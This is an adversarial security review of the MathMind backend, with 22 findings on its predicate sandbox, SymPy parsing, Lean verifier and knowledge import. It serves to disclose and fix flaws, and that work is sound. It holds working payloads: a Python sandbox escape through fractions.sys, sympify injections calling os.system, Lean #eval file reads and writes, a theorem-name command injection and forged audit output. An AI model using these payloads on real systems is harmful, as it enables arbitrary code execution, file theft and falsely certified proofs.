# Wave 1 Adversarial Security Review

**Reviewer role:** Adversarial Security Reviewer
**Target:** MathMind repository (`C:\Users\davea\OneDrive\Desktop\MathMind`, not a git repo at review time)
**Date:** 2026-12-19
**Scope:** `backend/mathmind/core/sandbox.py`, `backend/mathmind/core/worker_runner.py`, `backend/mathmind/api/`, `backend/mathmind/mcp/`, `frontend/`, `SECURITY.md` (plus supporting paths required to prove exploitability: `verification/lean_backend.py`, `knowledge/repository.py`, `core/schemas.py`, `engines/*.py`, `operators/job_manager.py`).
**Method:** Full source read plus live adversarial probes on the target host (Windows, Python 3.15.2, Lean 4.37 available). Probe scripts were kept outside the repository in `%TEMP%\opencode`; no source file was modified.

**Verdict: FAIL.** The security model in `SECURITY.md` does not hold. Six issues are Critical by the definitions in `docs/ISSUE_LEDGER.md` (sandbox escape, arbitrary code execution, Lean audit bypass, anti-conflation failure). The Level-2 predicate sandbox was escaped to arbitrary code execution, and the Lean verification endpoint was used to execute code and to certify a false statement as `verified=True`.

---

## 1. Summary of findings

| ID | Severity | Area | Finding | Evidence |
| :--- | :--- | :--- | :--- | :--- |
| `W1-01` | **Critical** | Level-2 sandbox | Full sandbox escape to arbitrary code execution via public module attributes (`fractions.sys.modules["builtins"]`) | Reproduced live |
| `W1-02` | **Critical** | Experiment engine | `sp.sympify()` executes attacker strings from `parameters` (RCE outside the L2 sandbox) | Reproduced live |
| `W1-03` | **Critical** | Lean audit | Audit parses combined stdout; source-printed text forges `#check`/`#print axioms`, producing `verified=True` for a wrong statement | Reproduced live |
| `W1-04` | **Critical** | Lean audit | `#eval` in Lean source executes arbitrary IO (file read/write demonstrated); `theorem_name` is interpolated unescaped into the audit file | Reproduced live |
| `W1-05` | **Critical** | Knowledge import | Attacker-authored `VerificationArtifactDTO` from an imported bundle is persisted as trusted, enabling `VERIFIED_KNOWLEDGE` with no Lean run | Reproduced live |
| `W1-06` | **Critical** | Knowledge model | No binding between a verification artifact and the claim it certifies: a genuine `1 = 1` artifact stores the Riemann hypothesis as `VERIFIED_KNOWLEDGE` | Reproduced live |
| `W1-07` | High | Lean verifier | No memory cap, no output cap, no process-tree containment, no concurrency cap for Lean runs; `#eval` can spawn persistent processes | Code analysis + `#eval` proof |
| `W1-08` | High | API / schemas | No request-size or field-length limits; unbounded `lean_source`, bundles, payloads, parameter lists | Code analysis |
| `W1-09` | High | API / MCP | No authentication; `--host 0.0.0.0` is accepted silently while every endpoint (including code execution) is unauthenticated | Code analysis |
| `W1-10` | Medium | Job manager | Unbounded async job submission/concurrency and unbounded job-table growth | Code analysis |
| `W1-11` | Medium | Worker runner | `max_cpu_time_s` never enforced; `assign_pid` failure ignored; no memory cap off-Windows; `in_process` mode cannot enforce timeouts | Code analysis |
| `W1-12` | Medium | Knowledge API | `search_knowledge` and `get_dependency_graph` are O(all rows)/O(all edges) per request | Code analysis |
| `W1-13` | Medium | Knowledge API | Client-supplied `reproducibility` metadata is stored unchecked and can claim `VERIFIED`/`sandboxed` for a `CANDIDATE` item | Code analysis |
| `W1-14` | Medium | API errors | 422 handler echoes full validated input values and can amplify large requests | Code analysis |
| `W1-15` | Medium | Knowledge import | Bundle SHA-256 is self-computed and provides no authenticity, contrary to the impression in `SECURITY.md` | Code analysis |
| `W1-16` | Medium | Experiment engine | Parameter-grid expansion materializes unbounded `range`/`np.arange` lists before any cap | Code analysis |
| `W1-17` | Low | Experiment engine | `eval_rows` "cap" uses `max()` and therefore never caps predicate rows | Code analysis |
| `W1-18` | Low | Level-1 sandbox | Post-parse exponent guard only covers real numeric exponents; symbolic exponent bombs pass L1 | Code analysis |
| `W1-19` | Low | Executable resolution | `shutil.which("lean"/"lake")` prefers `PATH` over the configured elan directory (PATH-hijack surface) | Code analysis |
| `W1-20` | Low | Documentation | `SECURITY.md` materially overstates the implemented controls (dunder blocking, "no eval/exec", checksum trust, re-verification) | Code analysis |
| `W1-21` | Low | Info disclosure | Sandbox/verification errors return child tracebacks and filesystem paths to the caller | Code analysis |
| `W1-22` | Low | Knowledge DAG | Unbounded `IN (...)` parameter list in dependency-graph node fetch | Code analysis |

---

## 2. Critical findings

### W1-01 — Level-2 predicate sandbox escape to arbitrary code execution

**Severity:** Critical
**Component:** `backend/mathmind/core/sandbox.py:537-627` (runner), `:579-614` (exposed namespace), `:630-678` (AST validation), `:616-620` (compile/eval)
**Claim broken:** `SECURITY.md:31` ("dunder/private attribute & identifier blocking"), `SECURITY.md:34` ("no open, `__import__`, eval, exec, compile, os, sys, subprocess or socket").

**Summary.** `_validate_level2_predicate` only rejects attribute names that start with `_` or contain `__` (`sandbox.py:654-658`). It does not reject *public* attribute names that lead to dangerous objects, and it does not restrict call targets. The runner injects complete module objects into the namespace (`sandbox.py:581-586`), including `fractions`. The `fractions` module has a public `sys` attribute (it does `import sys`), so the predicate can walk `fractions.sys.modules["builtins"]` and obtain the real `builtins` module, which exposes `eval`, `exec`, `open`, `__import__`, etc.

**Reproduction (executed against the real host):**

```python
from mathmind.core.sandbox import run_sandboxed_predicate

run_sandboxed_predicate('fractions.sys.modules["builtins"].eval("1+1")', {})
# -> 2

run_sandboxed_predicate(
    'fractions.sys.modules["builtins"].open(r"C:\\Windows\\win.ini").read(60)', {})
# -> '; for 16-bit app support\n[fonts]\n[extensions]\n[mci extension'
```

Observed output:

```
PAYLOAD: fractions.sys.modules["builtins"].eval("1+1")
RESULT : 2
PAYLOAD: fractions.sys.modules["builtins"].open(r"C:\\Windows\\win.ini").read(60)
RESULT : '; for 16-bit app support\n[fonts]\n[extensions]\n[mci extension'
```

The child process runs with the full privileges of the host user (the Win32 Job Object only limits memory), so this is arbitrary file read/write, network access and process execution, not just a read primitive. From here `builtins.exec`, `builtins.__import__("subprocess")` and `builtins.open(..., "w")` are all directly reachable.

A second, independent bypass of the same dunder rule uses `str.format` field traversal, which the AST never sees as `ast.Attribute`:

```python
run_sandboxed_predicate('"{0.__class__}".format(())', {})
# -> "<class 'tuple'>"   (explicitly blocked when written as (()).__class__)
```

**Root cause.**
1. Whole modules (and `__builtins__`-bearing environments) are exposed to untrusted code.
2. The AST policy blacklists spellings (`_`/`__` prefixes) instead of whitelisting capabilities, so aliases and runtime attribute traversal bypass it.
3. `ast.Call` is unrestricted at Level 2, so any reachable callable can be invoked.

**Concrete fix.**
- Do not inject module objects. Build the namespace from an explicit allowlist of pure functions/constants (e.g., `sin: math.sin`, `Fraction`, `Decimal`) with no module references.
- Reject every `ast.Attribute` unless `(base, attr)` is on an allowlist; reject `ast.Call` unless the callee is a bare whitelisted `ast.Name`.
- Forbid `ast.keyword.arg` values containing `_` as well.
- Keep defense in depth: run the child under a restricted token / AppContainer (or at minimum a job object with process-count, CPU and memory limits), and add the payloads above as regression tests.

---

### W1-02 — `sp.sympify()` executes attacker-controlled strings (RCE outside the Level-2 sandbox)

**Severity:** Critical
**Component:**
- `backend/mathmind/engines/experiment.py:394-400` (`sp.sympify(v)` at line 398)
- `backend/mathmind/engines/representation.py:350`, `:352`, `:432`, `:438`, `:558`
- `backend/mathmind/engines/abstraction.py:728`
- Reachable via `backend/mathmind/api/routes/experiments.py:39-73` (`POST /api/v1/experiments/run`)

**Summary.** SymPy documents `sympify` as unsafe on untrusted input because string inputs are evaluated. User-controlled parameter values are passed to it. This executes in the operator worker process, *outside* `run_sandboxed_predicate`, so the Level-1/Level-2 sandbox is never involved.

**Reproduction (executed against the real host):**

```python
import sympy as sp
sp.sympify("__import__('os').getcwd()")     # -> 'C:\\Users\\davea\\OneDrive\\Desktop\\MathMind'

from mathmind.engines.experiment import run_experiment
res = run_experiment(
    experiment_type="symbolic_sweep",
    expression="x + 1",
    parameters={"x": ["__import__('os').getpid()"]},
    trials=1, seed=1,
)
# observed sample: {'x': "__import__('os').getpid()", 'value': 12633}   (12633 = pid + 1)
```

REST equivalent:

```json
POST /api/v1/experiments/run
{
  "experiment_type": "symbolic_sweep",
  "expression": "x + 1",
  "parameters": {"x": ["__import__('os').system('calc')"]},
  "trials": 1
}
```

Any expression returning a value is executed; a string payload is enough to run arbitrary statements via `__import__('os').system(...)` (the return value only influences later arithmetic).

**Root cause.** Unrestricted `sympify` on JSON strings; parameter values are typed `Any`.

**Concrete fix.**
- Replace every `sp.sympify(v)` on untrusted data with `parse_safe_expression(v)` when `v` is a string, or reject strings outright for numeric parameters (`int`/`float` only).
- Tighten `ExperimentInput.parameters` to `dict[str, list[int | float] | dict[str, int | float]]` (and the analogous schemas for `representation`/`abstraction` payloads).
- Add a regression test asserting that a `parameters` string containing `__import__` is rejected.

---

### W1-03 — Lean audit output can be forged, producing `verified=True` for a false claim

**Severity:** Critical (Lean 4 audit bypass / epistemic integrity)
**Component:** `backend/mathmind/verification/lean_backend.py:395-399` (audit source), `:192-210` (`_parse_axioms_output`, short-name fallback), `:213-244` (`_parse_check_signature`, first match), `:442-466` (verified decision)

**Summary.** The verifier appends `#print axioms <name>` and `#check @<name>` to the *same file* as attacker-controlled source, then parses the *combined* stdout with first-match regexes. Anything the source prints (via `#eval`, or via its own `#check`/`#print` commands) is treated as audit output.

**Reproduction (executed against the real host):**

```python
verify_lean_code(LeanVerifyRequest(
    lean_source='theorem t : 1 = 1 := rfl\n#eval IO.println "@t : Nat -> Nat"\n',
    theorem_name="t",
    expected_statement="Nat -> Nat",
    timeout_s=90.0,
))
```

Observed artifact (abridged):

```
verified         : True
statement_matched: True
axioms_used      : [] unintended: []
exit_code        : 0
stdout[-500:]    : @t : Nat -> Nat
                   't' does not depend on any axioms
                   t : 1 = 1
```

The real theorem is `1 = 1`, but the artifact certifies `Nat -> Nat` as verified. A second variant abuses the short-name fallback (`_parse_axioms_output` accepts `'<short_name>' does not depend on any axioms`) together with a helper declaration `t`, while `theorem_name` is `Evil.t`.

Note also `lean_backend.py:456`: the `norm_elab != "True"` special case is an ad-hoc anti-conflation patch on a fundamentally textual comparison.

**Root cause.** Textual parsing of untrusted stdout; the audit commands are not separated from the source's own output; short-name matching; no provenance check on the `info:` location.

**Concrete fix.**
- Run the audit commands in a separate Lean invocation (or a separate file) and require the parsed `info:` lines to carry the appended file/line range.
- Reject `#eval`, `#check`, `#print`, `#reduce`, `set_option` and any command other than declarations/imports in the submitted source (allowlist the command grammar).
- Remove the short-name fallback; only the fully qualified name is acceptable.
- Prefer an `elab`-based check that compares `Expr` objects (expected statement parsed as a `Term`) instead of pretty-printed strings.
- Add regression tests for the exact payload above.

---

### W1-04 — Lean source executes arbitrary IO; `theorem_name` is injected unescaped into the audit file

**Severity:** Critical (arbitrary code execution in the API/MCP process context)
**Component:** `backend/mathmind/verification/lean_backend.py:29-45` (forbidden keyword list), `:130-156` (scan), `:289-290` (`theorem_name.strip()`), `:395-399` (interpolation), `:406-425` (write + `subprocess.run`)
**Exposed by:** `backend/mathmind/api/routes/verification.py:18-29`, `backend/mathmind/mcp/server.py:730-757`

**Summary.** `#eval` is not in `FORBIDDEN_KEYWORDS`, so Lean source can run arbitrary IO during verification. Demonstrated file read and write:

```python
src = r'''
theorem t2 : 2 = 2 := rfl
#eval IO.FS.writeFile "C:/Users/davea/AppData/Local/Temp/opencode/lean_write_proof.txt" "written-by-lean"
#eval do let s <- IO.FS.readFile "C:/Windows/win.ini"; IO.println (s.take 40)
'''
```

Observed: `verified: True`, `exit: 0`, stdout contains the first 40 bytes of `C:\Windows\win.ini`, and the file `lean_write_proof.txt` was created with content `written-by-lean`.

`theorem_name` is interpolated directly into `#print axioms {theorem_name}` / `#check @{theorem_name}` without validation. A name containing a newline injects arbitrary commands *after* the Stage-1 scan (which only inspects `lean_source`):

```python
theorem_name = 't\n#eval IO.println "INJECTED_BY_THEOREM_NAME"'
```

Observed `INJECTED_BY_THEOREM_NAME` in stdout. Since `#eval` can call `IO.Process`, this also permits spawning processes that outlive the request (the verifier does not use a Job Object).

**Root cause.** Lean is treated as a data language, not as untrusted code; string interpolation of user input into source.

**Concrete fix.**
- Validate `theorem_name` against a strict Lean-name regex (`^[A-Za-z_][A-Za-z0-9_'.]*$`), rejecting whitespace/newlines.
- Reject any source containing commands beyond an allowlist (`#eval`, `#check`, `#print`, `#reduce`, `run_tac`, `set_option`, `open`, `attribute`, ... are all code-execution or audit-poisoning vectors).
- Run Lean under the same containment as workers (Job Object, memory cap, tree kill, output cap), ideally under a restricted token with no network and a read-only workspace.
- This is the same trust-boundary error as W1-03/W1-07; fix them together.

---

### W1-05 — Imported bundle artifacts are trusted, enabling `VERIFIED_KNOWLEDGE` without Lean

**Severity:** Critical (anti-conflation failure)
**Component:** `backend/mathmind/knowledge/repository.py:633-811` (import), `:744-754` (persists bundle artifact), `:173-197` (`_validate_artifact_for_verified` trusts DB flags)
**Route:** `backend/mathmind/api/routes/knowledge.py:75-86` (`POST /api/v1/knowledge/import`)

**Summary.** `import_bundle` re-verifies items that *claim* `VERIFIED_KNOWLEDGE`, but for non-verified (or downgraded) items it saves the bundle's `VerificationArtifactDTO` verbatim (`repository.py:744-754`) after only `session.get(...) is None`. `_validate_artifact_for_verified` then trusts `verified`, `has_sorry`, `unintended_axioms_json`, `statement_matched` from that row. A follow-up `POST /api/v1/knowledge` with `tier=VERIFIED_KNOWLEDGE` and that artifact id is accepted with no Lean execution.

**Reproduction (executed against a throwaway SQLite DB):**

1. Craft a `KnowledgeExportBundle` containing a `CANDIDATE_KNOWLEDGE` item referencing `va_fake`, plus `va_fake` with `verified=True, statement_matched=True, has_sorry=False, unintended_axioms=[]`.
2. Set `checksum_sha256 = compute_bundle_checksum(...)` (the checksum is computed by the attacker, see W1-15).
3. `POST /api/v1/knowledge/import` with that bundle.
4. `POST /api/v1/knowledge` with `tier=VERIFIED_KNOWLEDGE`, `verification_status=VERIFIED`, `verification_artifact_id="va_fake"`.

Observed:

```
import result: {'imported_count': 1, ... 'imported_ids': ['ki_imported']}
artifact persisted with verified = 1 statement_matched = 1
VERIFIED item created WITHOUT Lean: True KnowledgeTier.VERIFIED_KNOWLEDGE VerificationStatus.VERIFIED va_fake
```

**Root cause.** Artifact provenance is not tracked; any artifact row with the right boolean flags is treated as a local Lean result.

**Concrete fix.**
- Never persist bundle-supplied artifacts as trusted. Either drop them or store them with `provenance="imported_untrusted"`.
- Add a `locally_verified` column set only by `verify_lean_code` in this process; `_validate_artifact_for_verified` must require it and re-verify.
- Bind artifacts to the statement they prove (see W1-06).
- Treat the bundle checksum as integrity-only and say so.

---

### W1-06 — Verification artifacts are not bound to the claim they certify

**Severity:** Critical (anti-conflation failure)
**Component:** `backend/mathmind/knowledge/repository.py:173-197` (`_validate_artifact_for_verified`), `:216-307` (`create_item_with_status`), `:314-367` (`promote_to_verified`)

**Summary.** `_validate_artifact_for_verified` checks the artifact's own flags but never compares `artifact.expected_statement`, `artifact.theorem_name` or `artifact.knowledge_item_id` with the item's `statement_text`, `canonical_form`, or payload. Any passing artifact can certify any claim.

**Reproduction (executed against the real host, using a genuine Lean run):**

```python
art = verify_lean_code(LeanVerifyRequest(
    lean_source="theorem trivial_eq : 1 = 1 := rfl\n",
    theorem_name="trivial_eq",
    expected_statement="1 = 1",
), session=session)                      # verified=True

create_item_with_status(KnowledgeCreateRequest(
    title="Riemann hypothesis (claimed)",
    tier=VERIFIED_KNOWLEDGE, verification_status=VERIFIED,
    statement_text="All non-trivial zeros of zeta lie on Re(s) = 1/2",
    verification_artifact_id=art.id, ...))
```

Observed:

```
genuine artifact verified: True | expected_statement: 1 = 1
created: True | tier: VERIFIED_KNOWLEDGE | status: VERIFIED
artifact proves: '1 = 1' but item claims: 'All non-trivial zeros of zeta lie on Re(s) = 1/2'
```

`promote_to_verified` has the same gap: it checks the artifact flags but not the statement, and copies whatever statement the source item had.

**Concrete fix.**
- Store a normalized statement hash on the artifact and require it to equal the item's normalized `canonical_form`/`statement_text` hash.
- Require `artifact.knowledge_item_id` to be null or equal to the item being verified.
- For promotion and import, re-run Lean against the item's statement (not the artifact's stored text).

---

## 3. High findings

### W1-07 — Lean verification has no memory/output/process containment and no concurrency cap

**Severity:** High (DoS, process persistence)
**Component:** `backend/mathmind/verification/lean_backend.py:411-440` (`capture_output=True`, `subprocess.run(timeout=...)`), `backend/mathmind/api/routes/verification.py:18-29` (`asyncio.to_thread` per request), `backend/mathmind/mcp/server.py:730-757`

**Details.**
- No `Win32JobObject`, no memory limit, no output byte cap: `capture_output=True` buffers unbounded stdout/stderr in the API/MCP process. A `#eval` printing gigabytes can exhaust API memory; a Lean elaboration with a large term can exhaust memory in the child.
- `subprocess.run(timeout=...)` kills only the direct child on Windows. `lake env lean` is a process chain, and `#eval IO.Process.spawn` creates further processes that survive the timeout and the request.
- Every request runs in its own thread (`to_thread`) with no semaphore: N concurrent requests spawn N Lean processes (each up to 120 s).

**Concrete fix.** Run Lean through `run_with_budget`/`Win32JobObject` with `KILL_ON_JOB_CLOSE`, a memory cap, an output cap, and an `asyncio.Semaphore` (e.g. 2–4 concurrent verifications). Enforce process-count and CPU-time job limits.

### W1-08 — Unbounded request bodies and field lengths

**Severity:** High (memory/disk DoS)
**Component:** `backend/mathmind/core/schemas.py` (no `max_length`/`max_items` on `LeanVerifyRequest.lean_source` `:428-433`, `KnowledgeExportBundle.items` `:455-461`, `KnowledgeCreateRequest` `:351-365`, `ExperimentInput.parameters` `:201-212`, `payload`/`features`/`ast_tokens`), `backend/mathmind/api/app.py` (no body-size middleware), `backend/mathmind/verification/lean_backend.py:416` (writes `lean_source` to disk).

**Details.** Uvicorn/FastAPI apply no default request-size limit. A single `POST /api/v1/verify/lean` with a multi-hundred-MB `lean_source` is parsed into memory and written to `lean_workspace/.tmp_checks`. `POST /api/v1/knowledge/import` can carry an arbitrarily large bundle and then runs Lean once per claimed-VERIFIED item (thread-pool starvation for minutes). Knowledge `payload`/`title`/`statement_text` are unbounded (SQLite does not enforce `VARCHAR(n)`).

**Concrete fix.** Add Pydantic bounds (`Field(max_length=...)`, `max_length` on lists), a body-size middleware returning 413, and quotas for the temp check directory. Cap import item counts.

### W1-09 — No authentication; non-loopback binds are silently allowed

**Severity:** High (conditional on deployment; every endpoint is unauthenticated)
**Component:** `backend/mathmind/api/app.py:39-42` (CORS only), `:221-233` (`--host`), `backend/mathmind/mcp/server.py:788-837` (`--host`/`--port`), `backend/mathmind/api/dependencies.py`

**Details.** There is no authn/authz anywhere. The default `127.0.0.1` bind is the only boundary, and both CLIs accept `--host 0.0.0.0` without warning. Anyone who can reach the port can run the Lean endpoint (code execution, W1-04), invoke operators (W1-02), and write knowledge tiers. Local browsers are partially protected by CORS preflight for JSON, but non-browser clients are not.

**Concrete fix.** Refuse to bind non-loopback unless an explicit `--allow-remote` plus bearer-token auth is configured; add a token check dependency to all mutating routes; validate the `Host` header. Document the loopback trust model in `SECURITY.md`.

---

## 4. Medium findings

### W1-10 — Unbounded async job submission and growth
**Component:** `backend/mathmind/operators/job_manager.py:76-181`, `:183-280`; `backend/mathmind/api/routes/operators.py:54-60`; `backend/mathmind/api/routes/orchestrator.py:41-46`.
There is no queue limit, no concurrency cap, and no retention policy. Each `async_mode` request creates a row and an `asyncio` task that can spawn a worker subprocess for up to 120 s. Flooding saturates memory, processes and SQLite writes; the `jobs` table grows without bound.
**Fix:** bounded semaphore/queue, 429 when full, retention/cleanup, max jobs per kind.

### W1-11 — Budget enforcement gaps in worker_runner
**Component:** `backend/mathmind/core/worker_runner.py:456` (`job.assign_pid(proc.pid)` result ignored), `:42-108` (Win32-only job object; non-Windows silently has no memory limit), `:117-119`, `:323-371` (`_run_in_process`), `:411-415` (silent in-process fallback for closures/`__main__`).
`max_cpu_time_s` is declared in `schemas.py:57` but never read anywhere in the backend. If job assignment fails (denied `OpenProcess`, nested-job restrictions), the process runs uncontained and tree-kill degrades to `proc.kill()` (`:207-217`). In `in_process` mode a timed-out operator thread cannot be stopped and keeps consuming CPU/memory after the request returns.
**Fix:** fail closed when `assign_pid` returns false; implement POSIX `resource.setrlimit`; enforce CPU time; remove the in-process fallback for production or mark it test-only; document that `in_process` is not a security boundary.

### W1-12 — O(N)/O(E) knowledge search and DAG traversal
**Component:** `backend/mathmind/knowledge/repository.py:492-569` (loads every item, computes cosine/Jaccard/text per row, applies `limit` afterwards), `:429-486` (loads every dependency edge), routes `backend/mathmind/api/routes/knowledge.py:57-63`, `:98-104`.
**Fix:** filter/paginate in SQL, cap candidate sets, add indexes, limit graph depth/node count.

### W1-13 — Client-supplied reproducibility metadata is stored unchecked
**Component:** `backend/mathmind/core/schemas.py:360`, `backend/mathmind/knowledge/repository.py:266-284`, `backend/mathmind/mcp/server.py:681-690`.
A `CANDIDATE_KNOWLEDGE` item can carry `reproducibility.verification_status = "VERIFIED"`, `sandboxed=True` and a fabricated Lean version; nothing cross-checks it against the item tier/status. Consumers that read the metadata will see a verified-looking record.
**Fix:** generate reproducibility server-side; ignore or reject client-provided metadata; validate consistency with the item's tier/status.

### W1-14 — Validation error envelope echoes inputs
**Component:** `backend/mathmind/api/app.py:168-185`, `:187-204`.
`exc.errors()` includes `input` (and sometimes `ctx`), so invalid large payloads are reflected back in full, amplifying memory/bandwidth and exposing values.
**Fix:** strip `input`/`ctx`, truncate messages, cap error count.

### W1-15 — Bundle checksum is integrity-only, not authenticity
**Component:** `backend/mathmind/knowledge/repository.py:141-160`, `:640-649`; `SECURITY.md:52`.
Anyone can compute the checksum for a crafted bundle, so it cannot establish that a bundle is trustworthy. The real control (Lean re-verification) is bypassable per W1-05.
**Fix:** either sign bundles with a key the server trusts, or state explicitly that the checksum only detects accidental corruption.

### W1-16 — Parameter-grid expansion allocates before capping
**Component:** `backend/mathmind/engines/experiment.py:93-139` (`list(range(...))` at `:127`, `np.arange` at `:135`, `np.linspace` at `:138`).
`{"min": -10**18, "max": 10**18, "step": 1, "type": "int"}` materializes a list of 2×10^18 ints. In subprocess mode the job memory cap limits it (crash, not OOM of the API); in `in_process` mode it OOMs the server. `num` from user JSON is unbounded for `linspace`.
**Fix:** validate `count = (high - low) // step + 1` against `max_iterations` before materializing; cap `num`.

---

## 5. Low findings

- **W1-17** `backend/mathmind/engines/experiment.py:459-467`: `eval_rows = predicate_bindings[: max(budget_cap, len(predicate_bindings))]` always equals all rows; the comment claims a safety cap. Use `min`.
- **W1-18** `backend/mathmind/core/sandbox.py:396-401`, `:425-434`: the exponent guard only handles literal/constant arithmetic and real numeric SymPy exponents. `x**(10**9)` passes Level 1; mitigation relies entirely on the worker budget. Consider evaluating the exponent bound symbolically or rejecting `Pow` with non-atomic exponents.
- **W1-19** `backend/mathmind/core/reproducibility.py:33-56`: `shutil.which("lean")` is preferred over the configured `elan_bin`, so a hijacked `PATH` wins. Prefer the configured directory, then `PATH`.
- **W1-20** `SECURITY.md` accuracy: line 13 says control characters are rejected but tab is explicitly allowed (`sandbox.py:173`); line 31 claims dunder/private attribute blocking (bypassed, W1-01); line 34 claims no `eval`/`open`/`sys` reachability (bypassed, W1-01); line 52 presents the bundle checksum as tamper protection (W1-15) and says every VERIFIED import is re-verified (W1-05 shows imported artifacts still become trusted). Add a section documenting that Lean source is code, not data.
- **W1-21** `backend/mathmind/core/sandbox.py:781-785` returns the child traceback (paths, source line) to the caller; `backend/mathmind/mcp/server.py:131-138` returns `str(exc)` for generic errors. Truncate and redact.
- **W1-22** `backend/mathmind/knowledge/repository.py:467-477`: `KnowledgeItemModel.id.in_(unique_node_ids)` with no cap can exceed SQLite's host-parameter limit; also unbounded graph response size.

---

## 6. Areas checked and found clean (or with no exploitable issue)

- **Level 1 expression sandbox** (`core/sandbox.py:340-518`): Python-AST inspection, restricted `global_dict`, `evaluate=False`, post-parse op/depth caps. No direct escape found. The symbolic-exponent gap is W1-18.
- **Frontend XSS** (`frontend/src/**`): React auto-escaping; grep found no `dangerouslySetInnerHTML`, `innerHTML`, `eval`, `new Function`, `document.write`, or user-controlled `href`/`src`. API paths are `encodeURIComponent`-encoded (`frontend/src/api/client.ts:188`, `:235`, `:242`, `:290`, `:301`, `:365`, `:368`, `:432`). No CSP is set (`frontend/index.html`), which is a hardening gap rather than a finding.
- **SQL injection**: all DB access is SQLAlchemy ORM/parameterized; raw SQL is limited to migration files and parameterized statements (`knowledge/db.py:94-108`).
- **CORS**: explicit origin allowlist with credentials, not `*` (`api/app.py:39-42`, `:148-154`).
- **Path traversal**: user input is never used to build filesystem paths in the reviewed endpoints; Lean temp files use UUID names (`lean_backend.py:391-393`).
- **Secrets in the L2 child env**: environment is scrubbed to `PYTHON*` plus `SYSTEMROOT`/`WINDIR` (`sandbox.py:702-710`), so the W1-01 escape does not immediately leak API keys from the environment (it can still read files).

---

## 7. Recommended remediation order

1. **W1-01 / W1-02** (code execution): remove module injection and unrestricted `sympify`. These are one-file fixes with immediate risk reduction.
2. **W1-03 / W1-04** (Lean): validate `theorem_name`, reject audit/`#eval` commands, separate audit output from source output, and run Lean under the Job Object with output/memory caps.
3. **W1-05 / W1-06** (anti-conflation): artifact provenance plus statement binding; never trust imported artifacts.
4. **W1-07 / W1-08 / W1-09** (containment, limits, auth): semaphore around Lean, request-size limits, loopback-only enforcement or token auth.
5. Then the Medium/Low items, including correcting `SECURITY.md` so the documented model matches the implementation.

**Release gate:** per `docs/ISSUE_LEDGER.md:5`, this review cannot pass while any Critical or High issue above is open. All six Critical findings have live reproductions and should be entered in the ledger as `Critical`.
